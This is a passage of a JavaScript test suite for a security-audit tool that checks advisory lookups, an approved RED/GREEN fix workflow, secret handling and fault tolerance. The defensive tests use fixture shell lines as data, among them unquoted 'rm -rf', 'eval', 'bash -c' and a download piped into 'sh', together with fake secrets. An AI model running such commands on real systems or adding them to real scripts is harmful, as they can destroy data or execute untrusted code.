  const other = { 'yarn.lock': 'corp-a@^1.0.0:\n  resolved "https://npm.corp.example/corp-a-1.0.0.tgz"\n', 'berry/yarn.lock': '"corp-a@workspace:libs/a":\n', 'pnpm-lock.yaml': "  corp-a:\n    specifier: ^1\n    version: link:../a\n", 'pnpm-workspace.yaml': 'overrides:\n  corp-a@>=1: ../libs/a\n', 'x/pnpm-workspace.yaml': "overrides:\n  corp-a: 'corp-b'\n", 'bun.lock': '{ "corp-a": ["corp-a@file:../a"] }' };
  for (const [f, body] of Object.entries(other)) assert.deepEqual(sent({}, { [f]: body }), ['lodash'], f);
  assert.deepEqual(sent({}, { 'yarn.lock': 'corp-a@^1.0.0:\n  resolved "https://registry.yarnpkg.com/corp-a/-/corp-a-1.0.0.tgz#abc"\n' }), ['corp-a', 'lodash'], 'a public yarn.lock is no record against a name');
  assert.deepEqual(sent({}, { 'pnpm-lock.yaml': '  corp-a@1.0.0:\n    resolution: {integrity: sha512-ab//cd+ef/g==}\n', 'yarn.lock': '"corp-a@npm:^1.0.0":\n  resolution: "corp-a@npm:1.0.0"\n' }), ['corp-a', 'lodash'], 'nor a checksum');
  // what says nothing about the origin
  for (const o of [{ scripts: { 'corp-a': 'node corp-a.js' }, engines: { node: '>=20' }, files: ['corp-a'], exports: { './corp-a': './corp-a.js' }, private: true }, { peerDependencies: { 'corp-a': '^1.0.0 || 2.x' }, peerDependenciesMeta: { 'corp-a': { optional: true } } }, { overrides: { 'corp-a@>=1.0.0 <2': '1.2.3' } }, { pnpm: { onlyBuiltDependencies: ['corp-a'] } }, { dependencies: { y: 'npm:corp-a@^1.0.0' } }]) assert.deepEqual(sent(pkg(o)), ['corp-a', 'lodash'], JSON.stringify(o));
  // through the command, with the coverage
  for (const [f, body] of [['app/package.json', JSON.stringify({ overrides: { 'corp-a@>=1.0.0 <2': F } })], ['pnpm-workspace.yaml', other['pnpm-workspace.yaml']], ['yarn.lock', other['yarn.lock']]]) {
    const o = await osv({}); const r = await audit(repo({ 'package-lock.json': JSON.stringify(lock), [f]: body }), ['--advisory-url', o.url]); await o.close();
    assert.deepEqual(o.seen.map((q) => JSON.parse(q.body).package.name), ['lodash'], f); assert.equal(part(r, 'advisories').status, 'partial'); assert.match(r.json.notes.join('\n'), /not looked up: npm corp-a \(/);
  }
});

// A repository with one confirmed risky pattern, a second one, a secret and a
// test that fails until fix.sh quotes its variable.
async function batchRepo() {
  const dir = repo({
    'fix.sh': '#!/bin/sh\nrm -rf $target\n', 'two.sh': '#!/bin/sh\neval "$1"\n', 'ci.cfg': keyed(V.keyed),
    'check.sh': '#!/bin/sh\ngrep -q \'rm -rf "$target"\' fix.sh\n',
  });
  const first = await audit(dir);
  const id = (file) => first.json.findings.find((f) => f.file === file).id;
  const ids = { fix: id('fix.sh'), two: id('two.sh'), secret: id('ci.cfg') };
  const verdicts = path.join(tmp('verdicts'), 'v.json');
  fs.writeFileSync(verdicts, JSON.stringify({ [ids.fix]: { status: 'confirmed', reason: 'read' }, [ids.secret]: { status: 'confirmed', reason: 'read' } }));
  const go = (...args) => run(dir, [...args]);
  const propose = (list) => go('--propose', list, '--offline', '--verdicts', verdicts);
  const ledger = () => fs.readFileSync(path.join(dir, 'docs/ai/security-audit/ledger.jsonl'), 'utf8').trim().split('\n').map((l) => JSON.parse(l));
  const T = ['--test', 'sh check.sh', '--test-file', 'check.sh'];
  return { dir, ids, go, propose, ledger, T, verdicts };
}
const FIXED = '#!/bin/sh\nrm -rf "$target"\n';

test('TEST-9507 a fix needs an approved batch and the same test failing, then passing', async () => {
  const { dir, ids, go, propose, ledger, T, verdicts } = await batchRepo();
  const none = await propose(ids.secret);
  assert.equal(none.rc, 3, 'a batch without an admitted item is refused'); assert.match(none.all, /secret is never changed/);
  assert.ok(!fs.existsSync(path.join(dir, 'docs/ai/security-audit/batch.json')), 'and nothing is recorded');
  const p = await propose(`${ids.fix},${ids.two},${ids.secret}`);
  assert.equal(p.rc, 0, p.all);
  const file = path.join(dir, 'docs/ai/security-audit/batch.json');
  const batch = () => JSON.parse(fs.readFileSync(file, 'utf8'));
  assert.deepEqual(batch().items.map((i) => i.id), [ids.fix]);
  const why = Object.fromEntries(batch().refused.map((x) => [x.id, x.reason]));
  assert.match(why[ids.two], /unverified/); assert.match(why[ids.secret], /secret/);
  assert.equal(git(dir, 'status', '--porcelain', '-uall').trim(), '', 'the batch is ignored by git');
  const refused = async (why2, ...args) => { const r = await go(...args); assert.equal(r.rc, 3, `${why2}: ${r.all}`); };
  await refused('unapproved', '--red', ids.fix, ...T);
  assert.equal((await go('--approve')).rc, 2, 'approval needs a name');
  assert.equal((await go('--approve', '--by', 'owner')).rc, 0);
  const good = fs.readFileSync(file, 'utf8');
  const edited = batch(); edited.items.push({ ...edited.items[0], id: ids.two }); fs.writeFileSync(file, JSON.stringify(edited));
  await refused('edited after approval', '--red', ids.two, ...T);
  fs.writeFileSync(file, good);
  await refused('not in the batch', '--red', ids.two, ...T);
  await refused('GREEN without RED', '--green', ids.fix);
  await refused('a passing test is no RED', '--red', ids.fix, '--test', 'true', '--test-file', 'check.sh');
  await refused('a missing command is no RED', '--red', ids.fix, '--test', 'no-such-command-xyz', '--test-file', 'check.sh');
  await refused('a missing test file', '--red', ids.fix, '--test', 'sh check.sh', '--test-file', 'nope.sh');
  assert.ok(!ledger().some((e) => e.status === 'red-test'));
  const red = await go('--red', ids.fix, ...T);
  assert.equal(red.rc, 0, red.all);
  await refused('GREEN before the fix', '--green', ids.fix);
  put(dir, { 'fix.sh': `${FIXED}rm -rf $other\n` });
  await refused('the defect only moved to another spelling', '--green', ids.fix);
  put(dir, { 'fix.sh': '#!/bin/sh\n# rm -rf "$target"\nrm -rf $target\n' });
  await refused('test passes but the finding is still there', '--green', ids.fix);
  put(dir, { 'fix.sh': FIXED });
  const test0 = fs.readFileSync(path.join(dir, 'check.sh'), 'utf8');
  put(dir, { 'check.sh': '#!/bin/sh\nexit 0\n' });
  await refused('the test changed after RED', '--green', ids.fix);
  put(dir, { 'check.sh': test0 });
  const green = await go('--green', ids.fix);
  assert.equal(green.rc, 0, green.all);
  await refused('RED after the fix', '--red', ids.fix, ...T);
  const steps = ledger().filter((e) => e.id === ids.fix);
  assert.deepEqual(steps.map((e) => e.status), ['red-test', 'fixed']);
  assert.ok(steps[0].rc !== 0 && steps[1].rc === 0 && steps[0].test === steps[1].test);
  assert.equal(ledger()[0].approved_by, 'owner');
  // a finding judged false cannot enter a batch
  const other = await batchRepo();
  fs.writeFileSync(other.verdicts, JSON.stringify({ [other.ids.fix]: { status: 'false-positive', reason: 'read' } }));
  await other.propose(other.ids.fix);
  assert.equal((await other.go('--approve', '--by', 'owner')).rc, 3, 'an empty batch cannot be approved');
  assert.equal((await other.propose('risk-00000000')).rc, 3, 'an unknown id');
  void verdicts;
  // a file that can no longer be read is not a fix
  const LOCK = (v) => JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/p': { version: v, resolved: `https://registry.npmjs.org/p/-/p-${v}.tgz` } } });
  const lk = repo({ 'package-lock.json': LOCK('1.0.0'), 'open.sh': '#!/bin/sh\nrm -rf $T\n', 'l.sh': '! grep -q 1.0.0 package-lock.json\n', 'o.sh': '! grep -q "^rm -rf .T" open.sh\n' });
  const o = await osv({ 'npm:p': [adv('GHSA-p', 'npm', 'p', R('0', '2.0.0'))] });
  const seen = await audit(lk, ['--advisory-url', o.url]);
  const pick = (f) => seen.json.findings.find((x) => x.file === f).id;
  const vp = path.join(tmp('v'), 'v.json'); fs.writeFileSync(vp, JSON.stringify({ [pick('open.sh')]: { status: 'confirmed', reason: 'read' } }));
  const step = async (rc, ...args) => { const q = await run(lk, args); assert.equal(q.rc, rc, `${args[0]}: ${q.all}`); return q.all; };
  await step(0, '--propose', `${pick('package-lock.json')},${pick('open.sh')}`, '--advisory-url', o.url, '--verdicts', vp);
  await step(0, '--approve', '--by', 'owner');
  await step(0, '--red', pick('package-lock.json'), '--test', 'sh l.sh', '--test-file', 'l.sh');
  await step(0, '--red', pick('open.sh'), '--test', 'sh o.sh', '--test-file', 'o.sh');
  put(lk, { 'package-lock.json': '<<<<<<< broken\n', 'open.sh': "#!/bin/sh\necho 'x\n  rm -rf $T\n" });
  assert.match(await step(3, '--green', pick('package-lock.json')), /cannot be read/);
  assert.match(await step(3, '--green', pick('open.sh')), /cannot be read/);
  put(lk, { 'package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/p': { version: '1.0.1' } } }) });
  assert.match(await step(3, '--green', pick('package-lock.json')), /no longer looked up/, 'a package that is not looked up is not fixed');
  put(lk, { 'open.sh': '#!/bin/sh\n"$R" rm -rf $T\n' }); assert.match(await step(3, '--green', pick('open.sh')), /open\.sh has 1 line that is not judged and was not there at --red: .*open\.sh:2.*--judged-by/, 'a command that cannot be judged is not a fix by itself');
  put(lk, { 'package-lock.json': LOCK('2.0.0'), 'open.sh': '#!/bin/sh\nrm -rf "$T"\n' });
  await step(0, '--green', pick('package-lock.json'));
  await step(0, '--green', pick('open.sh'));
  // a deleted lock file is not a clean GREEN; a reader is named only where the audit does not see the file
  await step(2, '--green', pick('package-lock.json'), '--judged-by', 'reviewer');
  fs.rmSync(path.join(lk, 'package-lock.json')); assert.match(await step(3, '--green', pick('package-lock.json')), /tracked but not read/);
  git(lk, 'rm', '-q', '--cached', 'package-lock.json'); assert.match(await step(3, '--verify', '--sweep-cmd', 'true'), /package-lock\.json is no longer read\./);
  assert.match(await step(3, '--green', pick('package-lock.json')), /package-lock\.json is no longer read\. .*--judged-by/);
  assert.match(await step(0, '--green', pick('package-lock.json'), '--judged-by', 'reviewer'), /GREEN recorded, but not from the audit: package-lock\.json is no longer read/);
  await o.close();
  // the same advisory for the same package in a new lock file beside the manifest is not a fix
  const mv = repo({ 'package.json': JSON.stringify({ dependencies: { q: '^1.0.0' } }), 'm.sh': 'test -f done\n' });
  const o5 = await osv({ 'npm:q': [adv('GHSA-q', 'npm', 'q', R('0', '3.0.0'))] });
  const A5 = ['--advisory-url', o5.url, '--public', 'q'];
  const id5 = (await audit(mv, A5)).json.findings[0].id;
  const s5 = async (rc, ...args) => { const q = await run(mv, args); assert.equal(q.rc, rc, `${args[0]}: ${q.all}`); return q.all; };
  await s5(0, '--propose', id5, ...A5); await s5(0, '--approve', '--by', 'owner'); await s5(0, '--red', id5, '--test', 'sh m.sh', '--test-file', 'm.sh');
  const LQ = (e) => JSON.stringify({ lockfileVersion: 3, packages: e });
  const Q = (v, host) => ({ 'node_modules/q': { version: v, resolved: `https://${host}/q/-/q-${v}.tgz` } });
  const lockNow = (body) => { put(mv, { 'package-lock.json': body, done: '' }); git(mv, 'add', '-A'); };
  lockNow(LQ(Q('1.0.0', 'registry.npmjs.org'))); assert.match(await s5(3, '--green', id5), /package-lock\.json/);
  lockNow('{ broken'); await s5(3, '--green', id5);
  lockNow(LQ({})); await s5(3, '--green', id5);
  put(mv, { 'package.json': JSON.stringify({ dependencies: { q: '^3.0.0' } }) }); lockNow(LQ(Q('3.0.1', 'registry.npmjs.org'))); await s5(0, '--green', id5);
  await o5.close();
  // a torn batch file is refused by name, and no temporary file stays behind
  put(lk, { 'docs/ai/security-audit/batch.json': '{"batch_id": "ba' });
  assert.match(await step(3, '--green', pick('open.sh')), /batch\.json cannot be read/);
  assert.deepEqual(fs.readdirSync(path.join(lk, 'docs/ai/security-audit')).sort(), ['.gitignore', 'batch.json', 'ledger.jsonl']);
});

test('TEST-9507 GREEN for a pattern rests on the test and on a reader, not on the scan', async () => {
  // the usual fix of a download piped into a shell is a form the audit never judges
  const d = repo({ 'i.sh': '#!/bin/sh\ncurl -fsS u | sh\n', 't.sh': "! grep -q '| sh' i.sh\n", 'k.sh': '#!/bin/sh\nrm -rf $T\nbash -c "$v"\n', 'u.sh': "! grep -q '^rm -rf .T' k.sh\n", 'n.sh': 'true\n' });
  const seen = await audit(d); const id = (f) => seen.json.findings.find((x) => x.file === f).id; const [i, k] = [id('i.sh'), id('k.sh')];
  const vp = path.join(tmp('v'), 'v.json'); fs.writeFileSync(vp, JSON.stringify({ [i]: { status: 'confirmed', reason: 'read' }, [k]: { status: 'confirmed', reason: 'read' } }));
  const step = async (rc, ...args) => { const q = await run(d, args); assert.equal(q.rc, rc, `${args.join(' ')}: ${q.all}`); return q.all; };
  const steps = () => fs.readFileSync(path.join(d, 'docs/ai/security-audit/ledger.jsonl'), 'utf8').trim().split('\n').map((l) => JSON.parse(l));
  await step(0, '--propose', `${i},${k}`, '--offline', '--verdicts', vp); await step(0, '--approve', '--by', 'owner');
  await step(0, '--red', i, '--test', 'sh t.sh', '--test-file', 't.sh'); await step(0, '--red', k, '--test', 'sh u.sh', '--test-file', 'u.sh');
  assert.equal(steps().at(-1).not_judged.length, 1);
  put(d, { 'i.sh': '#!/bin/sh\ncurl -fsS -o f u\nshasum -c f.sum || exit 1\nsh f\n' });
  assert.match(await step(3, '--green', i), /i\.sh has 1 line that is not judged and was not there at --red: .*i\.sh:2.*--judged-by/);
  assert.ok(!steps().some((e) => e.status === 'fixed'), 'nothing is recorded');
  const ok = await step(0, '--green', i, '--judged-by', 'reviewer'); assert.match(ok, /i\.sh:2/, 'the lines are shown'); assert.match(ok, /best effort/); assert.match(ok, /no proof of safety/);
  assert.equal(steps().at(-1).judged_by, 'reviewer'); assert.equal(steps().at(-1).not_judged.length, 1);
  // a line that was not judged before the fix is shown, and does not stop it
  put(d, { 'k.sh': '#!/bin/sh\nrm -rf "$T"\nbash -c "$v"\n' }); const same = await step(0, '--green', k); assert.match(same, /k\.sh:3/); assert.ok(!('judged_by' in steps().at(-1)));
  assert.equal((await run(d, ['--status', '--judged-by', 'x'])).rc, 2, 'only GREEN takes it'); assert.equal((await run(d, ['--green', i, '--judged-by'])).rc, 2);
  // what was read at GREEN does not stop --verify, a line that came later does
  put(d, { 'k.sh': '#!/bin/sh\nrm -rf "$T"\nbash -c "$v"\nbash -c "$w"\n' }); assert.match(await step(3, '--verify', '--sweep-cmd', 'true'), /k\.sh has 1 line that is not judged and was not there at --green: .*k\.sh:4/);
  put(d, { 'k.sh': '#!/bin/sh\nrm -rf "$T"\nbash -c "$v"\n' }); const pass = await step(0, '--verify', '--sweep-cmd', 'true'); assert.match(pass, /VERIFY PASS/); assert.match(pass, /no proof of safety/);
});

test('TEST-9507 GREEN compares the lines that are not judged with the --red of its own finding, by their text', async () => {
  const U = (...names) => names.map((v) => `bash -c "$${v}"\n`).join(''); // one line that is not judged for each name
  // an approved batch of both findings of a.sh; the test of each looks for a word in the file
  const start = async (text, name = 'a.sh') => {
    const d = repo({ [name]: text, 't.txt': 't\n' }); const seen = await audit(d); const id = (rule) => seen.json.findings.find((f) => f.rule === rule)?.id;
    const vp = path.join(tmp('v'), 'v.json'); fs.writeFileSync(vp, JSON.stringify(Object.fromEntries(seen.json.findings.map((f) => [f.id, { status: 'confirmed', reason: 'read' }]))));
    const step = async (rc, ...args) => { const q = await run(d, args); assert.equal(q.rc, rc, `${args.join(' ')}: ${q.all}`); return q.all; };
    await step(0, '--propose', seen.json.findings.map((f) => f.id).join(','), '--offline', '--verdicts', vp); await step(0, '--approve', '--by', 'owner');
    return { d, step, put: (t) => put(d, { [name]: t }), red: (i, word) => step(0, '--red', i, '--test', `grep -q ${word} ${name} README`, '--test-file', 't.txt'), verify: (rc) => step(rc, '--verify', '--sweep-cmd', 'true'),
      rm: id('shell-rm-unquoted'), ev: id('shell-eval'), last: () => JSON.parse(fs.readFileSync(path.join(d, 'docs/ai/security-audit/ledger.jsonl'), 'utf8').trim().split('\n').at(-1)) };
  };
  const NEW = /not judged and (?:was|were) not there at --red: .*--judged-by/; const LATER = /not judged and (?:was|were) not there at --green: .*--judged-by/;
  // the second finding of a file: its own --red counts, not that of the first
  let r = await start(`rm $x\neval $y\n${U('a', 'b', 'c')}`); await r.red(r.rm, 'ONE'); r.put(`# ONE\neval $y\n${U('a')}`); await r.step(0, '--green', r.rm);
  await r.red(r.ev, 'TWO'); r.put(`# ONE TWO\n${U('a', 'new1', 'new2')}`); assert.match(await r.step(3, '--green', r.ev), NEW);
  // read lines pass --verify for the first finding, too
  await r.step(0, '--green', r.ev, '--judged-by', 'reviewer'); assert.match(await r.verify(0), /VERIFY PASS/);
  // lines that came between the GREEN of one finding and the --red of the next were read by nobody
  r = await start(`rm $x\neval $y\n`); await r.red(r.rm, 'ONE'); r.put(`# ONE\neval $y\n`); await r.step(0, '--green', r.rm); r.put(`# ONE\neval $y\n${U('v')}`);
  await r.red(r.ev, 'TWO'); r.put(`# ONE TWO\n${U('v')}`); await r.step(0, '--green', r.ev); assert.match(await r.verify(3), LATER);
  await r.step(0, '--green', r.rm, '--judged-by', 'reviewer'); assert.match(await r.verify(0), /VERIFY PASS/); // and a reader closes it
  // a reader of one finding vouches for the lines that were shown as new, not for the others of the file
  r = await start(`rm $x\neval $y\n`); await r.red(r.rm, 'ONE'); r.put(`# ONE\neval $y\n`); await r.step(0, '--green', r.rm); r.put(`# ONE\neval $y\n${U('v')}`);
  await r.red(r.ev, 'TWO'); r.put(`# ONE TWO\n${U('v', 'w')}`); assert.match(await r.step(0, '--green', r.ev, '--judged-by', 'reviewer'), /read by reviewer: a\.sh:3\./); assert.match(await r.verify(3), /has 1 line that is not judged and was not there at --green: a\.sh:2\./);
  // lines added after GREEN
  r = await start(`rm $x\n${U('a', 'b', 'c')}`); await r.red(r.rm, 'ONE'); r.put(`# ONE\n${U('a')}`); await r.step(0, '--green', r.rm); r.put(`# ONE\n${U('a', 'b', 'c')}`); assert.match(await r.verify(3), LATER);
  r.put(`# ONE\n\n  ${U('a')}`); await r.verify(0); // moved and indented, the same line
  // a refused GREEN is not undone by the --red of another finding, nor by a second --red of its own
  r = await start(`rm $x\neval $y\n`); await r.red(r.rm, 'ONE'); r.put(`# ONE\n${U('v')}eval $y\n`); await r.step(3, '--green', r.rm); await r.red(r.ev, 'TWO'); assert.match(await r.step(3, '--green', r.rm), NEW);
  r.put(`rm $x\n${U('v')}eval $y\n`); await r.red(r.rm, 'ONE'); r.put(`# ONE\n${U('v')}eval $y\n`); assert.match(await r.step(3, '--green', r.rm), NEW);
  // the same number of lines, but another text; the same text twice; a line continued with a backslash
  r = await start(`rm $x\n${U('a')}`); await r.red(r.rm, 'ONE'); r.put(`# ONE\n${U('b')}`); assert.match(await r.step(3, '--green', r.rm), NEW);
  r.put(`# ONE\n${U('a', 'a')}`); assert.match(await r.step(3, '--green', r.rm), /has 1 line that is not judged/); r.put(`# ONE\n${U('a')}`); await r.step(0, '--green', r.rm);
  r = await start('rm $x\nbash \\\n  -c "$a"\n'); await r.red(r.rm, 'ONE'); r.put('# ONE\nbash \\\n  -c "$b"\n'); assert.match(await r.step(3, '--green', r.rm), NEW);
  r.put('# ONE\nbash \\\n  -c "$a"\n'); const note = await r.step(0, '--green', r.rm); assert.match(note, /compares the text of these lines only/); assert.ok(!note.includes('$a')); // the limit is said, no text is shown
  assert.ok(r.last().not_judged.every((k) => /^[0-9a-f]{8}$/.test(k)), 'the ledger holds digests, no text');
  // a file that could not be read to its end at --red and still cannot: never a clean GREEN
  const OPEN = /cannot be read to its end/; const REC = /GREEN recorded, but not from the audit/;
  r = await start("rm $x\necho 'open\n"); await r.red(r.rm, 'ONE'); r.put("# ONE\necho 'open\n"); assert.match(await r.step(3, '--green', r.rm), /cannot be read to its end.*--judged-by/);
  let g = await r.step(0, '--green', r.rm, '--judged-by', 'reviewer'); assert.match(g, OPEN); assert.match(g, REC); assert.equal(r.last().unseen, 'open'); assert.match(await r.verify(0), OPEN);
  // a file that is no longer scanned: renamed kind, untracked, deleted
  for (const [why, change] of Object.entries({
    'no shebang': (q) => q.put('# ONE\nls\n'), 'another language': (q) => q.put('#!/usr/bin/env node\n// ONE\n'), untracked: (q) => { q.put('#!/bin/sh\n# ONE\n'); git(q.d, 'rm', '-q', '--cached', 'tool'); }, deleted: (q) => { fs.rmSync(path.join(q.d, 'tool')); put(q.d, { README: 'ONE\n' }); },
  })) {
    const q = await start('#!/bin/sh\nrm $x\n', 'tool'); await q.red(q.rm, 'ONE'); change(q); assert.match(await q.step(3, '--green', q.rm), /tool is no longer read as a shell file.*--judged-by/, why);
    g = await q.step(0, '--green', q.rm, '--judged-by', 'reviewer'); assert.match(g, /no longer read as a shell file/, why); assert.match(g, REC, why); assert.equal(q.last().unseen, 'gone', why); assert.match(await q.verify(0), /no longer read as a shell file/, why);
  }
  // scanned at GREEN and no longer at --verify
  const q = await start('#!/bin/sh\nrm $x\n', 'tool'); await q.red(q.rm, 'ONE'); q.put('#!/bin/sh\n# ONE\n'); assert.match(await q.step(0, '--green', q.rm), /GREEN recorded for /); q.put('# ONE\n'); assert.match(await q.verify(3), /no longer read as a shell file/);
});

test('TEST-9507 no digest is kept of a line that the secrets part reports; a reader is needed for it', async () => {
  const V = j('Zk4', 'qT9', 'wLm2', 'Xv7'); const S1 = `password="${V}" bash -c "$a"\n`; const plain = 'bash -c "$b"\n';
  const d = repo({ 'a.sh': `rm $x\n${S1}${plain}`, 't.txt': 't\n' }); const seen = await audit(d); const id = seen.json.findings.find((f) => f.rule === 'shell-rm-unquoted').id;
  assert.ok(secrets(seen).some((f) => f.file === 'a.sh' && f.line === 2));
  const vp = path.join(tmp('v'), 'v.json'); fs.writeFileSync(vp, JSON.stringify({ [id]: { status: 'confirmed', reason: 'read' } }));
  const step = async (rc, ...args) => { const q = await run(d, args); assert.equal(q.rc, rc, `${args[0]}: ${q.all}`); assert.ok(!q.all.includes(V)); return q.all; };
  const log = path.join(d, 'docs/ai/security-audit/ledger.jsonl'); const last = () => JSON.parse(fs.readFileSync(log, 'utf8').trim().split('\n').at(-1));
  await step(0, '--propose', id, '--offline', '--verdicts', vp); await step(0, '--approve', '--by', 'owner'); await step(0, '--red', id, '--test', 'grep -q ONE a.sh', '--test-file', 't.txt');
  const key = (t) => createHash('sha256').update(t).digest('hex').slice(0, 8); const none = [S1, S1.trimEnd()].map(key);
  assert.deepEqual(last().not_judged, ['reader', key(plain.trimEnd())]);
  // the line was there at --red, but the audit keeps nothing to tell whether it is the same
  put(d, { 'a.sh': `# ONE\n${S1}${plain}` }); assert.match(await step(3, '--green', id), /has 1 line that the secrets part reports and that is not judged: a\.sh:2;.*--judged-by/);
  assert.match(await step(0, '--green', id, '--judged-by', 'reviewer'), /read by reviewer: a\.sh:2/); assert.equal(last().judged_by, 'reviewer'); await step(0, '--verify', '--sweep-cmd', 'true');
  const all = fs.readFileSync(log, 'utf8'); for (const n of none) assert.ok(!all.includes(n)); assert.ok(!all.includes(V));
});

test('TEST-9508 the sweep result is recorded and a red batch stops the next one', async () => {
  const { dir, ids, go, propose, ledger, T } = await batchRepo();
  await propose(ids.fix); await go('--approve', '--by', 'owner');
  assert.equal((await go('--verify', '--sweep-cmd', 'true')).rc, 3, 'verify before RED and GREEN');
  assert.equal((await go('--red', ids.fix, ...T)).rc, 0);
  assert.equal((await propose(ids.fix)).rc, 3, 'an unfinished batch blocks the next');
  put(dir, { 'fix.sh': FIXED });
  assert.equal((await go('--green', ids.fix)).rc, 0);
  assert.equal((await propose(ids.fix)).rc, 3, 'an unverified batch blocks the next');
  const red = await go('--verify', '--sweep-cmd', 'touch swept; exit 7');
  assert.equal(red.rc, 5, red.all);
  assert.ok(fs.existsSync(path.join(dir, 'swept')), 'the sweep ran');
  const last = () => ledger().at(-1);
  assert.equal(last().status, 'red'); assert.equal(last().sweep.rc, 7);
  const next = await propose(ids.fix);
  assert.equal(next.rc, 3); assert.match(next.all, /red/);
  // a revert must be real and swept green
  assert.equal((await go('--verify', '--reverted', '--sweep-cmd', 'true')).rc, 3, 'the fix is still in place');
  put(dir, { 'fix.sh': '#!/bin/sh\nrm -rf $target\n' });
  assert.equal((await go('--verify', '--reverted', '--sweep-cmd', 'false')).rc, 5);
  assert.equal((await go('--verify', '--reverted', '--sweep-cmd', 'true')).rc, 0);
  assert.equal(last().status, 'reverted');
  assert.equal((await propose(ids.fix)).rc, 0, 'a proven revert unblocks');
  // an item that another change removed does not lock the batch for good
  await go('--approve', '--by', 'owner'); assert.equal((await go('--red', ids.fix, ...T)).rc, 0);
  fs.rmSync(path.join(dir, 'fix.sh'));
  assert.equal((await go('--verify', '--reverted', '--sweep-cmd', 'true')).rc, 0);
  assert.equal(last().status, 'reverted');
  put(dir, { 'fix.sh': '#!/bin/sh\nrm -rf $target\n' });
  assert.equal((await propose(ids.fix)).rc, 0);
  // the green path: verify runs the item's test again before the sweep
  await go('--approve', '--by', 'owner'); await go('--red', ids.fix, ...T);
  put(dir, { 'fix.sh': FIXED }); assert.equal((await go('--green', ids.fix)).rc, 0);
  put(dir, { 'fix.sh': '#!/bin/sh\necho gone\n' });
  assert.equal((await go('--verify', '--sweep-cmd', 'true')).rc, 3, 'the test no longer passes');
  put(dir, { 'fix.sh': FIXED });
  // a project without the default sweep: nothing is run and nothing is recorded
  assert.ok(!fs.existsSync(path.join(dir, 'tests/skills/test-framework.sh'))); const before = ledger().length; const none = await go('--verify');
  assert.equal(none.rc, 3, none.all); assert.match(none.all, /no default sweep .*--sweep-cmd/); assert.equal(ledger().length, before, 'no red record for a check that did not run');
  assert.equal((await go('--verify', '--sweep-cmd', 'true')).rc, 0);
  assert.equal(last().status, 'pass'); assert.equal(last().sweep.rc, 0);
  assert.match((await go('--status')).stdout, /pass/);
  const src = fs.readFileSync(SCRIPT, 'utf8');
  assert.ok(src.includes('bash .aai/scripts/aai-run-tests.sh bash tests/skills/test-framework.sh'), 'default sweep through the dispatcher');
  assert.ok(src.includes('powershell -NoProfile -File .aai/scripts/aai-run-tests.ps1'));
});

// The faults are put into a copy of the scripts: the real ones have no switch for them.
const PART = 'lib/security-audit-part.mjs'; const RUNNER = 'lib/security-audit-runner.mjs';
// seconds: the time limit of the part `cls`; the others keep theirs, however busy the machine is
function faulty(edits, seconds = 0, cls = 'risky-pattern') {
  const layer = tmp('layer'); fs.cpSync(path.join(ROOT, '.aai/scripts'), layer, { recursive: true });
  if (seconds) edits = [...edits, [RUNNER, 'the time limit of a part`), LIMIT_MS);', `the time limit of a part\`), cls === '${cls}' ? ${seconds * 1000} : LIMIT_MS);`]];
  for (const [file, from, to] of edits) { const f = path.join(layer, file); const s = fs.readFileSync(f, 'utf8'); assert.equal(s.split(from).length, 2, `${file}: ${from}`); fs.writeFileSync(f, s.replace(from, () => to)); }
  return path.join(layer, 'security-audit.mjs');
}
const FOUND = 'const found = (list) => { for (let i = 0; i < list.length; i += 200) tell({ found: list.slice(i, i + 200) }); };';
const READING = 'const reading = (file) => tell({ at: file === null ? null : clip(file) });';
// after the first finding of a class, or when a file is read
const afterOne = (cls, fault) => [PART, FOUND, `const found = (list) => { for (const f of list) { tell({ found: [f] }); if (f.class === '${cls}') { ${fault} } } };`];
const onFile = (file, fault) => [PART, READING, `const reading = (file) => { tell({ at: file }); if (file === '${file}') { ${fault} } };`];
const isThere = (pid) => { try { process.kill(pid, 0); return true; } catch { return false; } };
const goneSoon = async (pids) => { for (let k = 0; k < 100 && pids.some(isThere); k += 1) await new Promise((r) => { setTimeout(r, 100); }); return !pids.some(isThere); };
const ROWS = { secret: ['secrets in files', 'secrets in history'], vulnerability: ['advisories'], 'risky-pattern': ['shell patterns', 'node patterns'] };

test('TEST-9504 a part that hangs, crashes or answers with something else leaves the report and what was found', async () => {
  const V1 = V.github; const server = await osv({ 'npm:jquery': [adv('GHSA-one1', 'npm', 'jquery', [{ introduced: '0' }]), adv('GHSA-two2', 'npm', 'jquery', [{ introduced: '0' }])] });
  const dir = repo({ 'a.cfg': keyed(V.keyed), 'b.cfg': keyed(V.old), 'package-lock.json': JSON.stringify({ packages: { 'node_modules/jquery': { version: '3.4.0', resolved: 'https://registry.npmjs.org/jquery/-/jquery-3.4.0.tgz' } } }), 'a.sh': 'rm -rf $a\n', 'b.sh': 'rm -rf $b\n', 'c.mjs': 'eval(x);\n' });
  const whole = await audit(dir, ['--advisory-url', server.url]); assert.equal(whole.rc, 0, whole.all); const of = (r, cls) => r.json.findings.filter((f) => f.class === cls).length;
  const faults = {
    throw: [`throw new TypeError('${V1}');`, /ended early: an unexpected TypeError/], reject: [`Promise.reject(new Error('${V1}')); await0();`, /ended early/], kill: ["process.kill(process.pid, 'SIGKILL');", /ended early with SIGKILL/], quit: ['process.exit(0);', /ended early with exit 0/],
    text: [`fs.writeSync(1, '${V1}\\n');`, /cannot be read/], half: ["fs.writeSync(1, '{\"done\":{\"rows\":['); process.exit(0);", /cannot be read/], shape: ["tell({ found: [{ ...f, status: 'fine' }] });", /cannot be read/], extra: [`tell({ found: [{ ...f, more: '${V1}' }] });`, /cannot be read/],
    early: ["tell({ done: { rows: [], notes: [], files: [] } });", /cannot be read/], proto: ["fs.writeSync(1, '{\"toString\":1}\\n');", /cannot be read/], class: ["tell({ found: [{ ...f, class: 'other' }] });", /cannot be read/], much: [`const b = Buffer.from(\`{"words":[]}\${' '.repeat(100000)}\\n\`); for (;;) for (let o = 0; o < b.length;) { try { o += fs.writeSync(1, b, o); } catch { /* the pipe is full */ } }`, /found more than one report can hold/], line: ["for (;;) { try { fs.writeSync(1, 'x'.repeat(100000)); } catch { /* the pipe is full */ } }", /found more than one report can hold/], loop: ['for (;;) {}', /stopped after 10 minutes, the time limit/],
  };
  const check = (r, cls, why, name) => {
    assert.equal(r.rc, 4, name); assert.match(r.json.verdict, /^INCOMPLETE/, name); assert.ok(!r.text.includes(V1) && !r.md.includes(V1) && !r.all.includes(V1), `${name}: the text of an error is shown`);
    for (const [c, rows] of Object.entries(ROWS)) for (const row of rows) {
      const p = part(r, row); if (c !== cls) { assert.deepEqual(p, part(whole, row), `${name}: ${row}`); continue; }
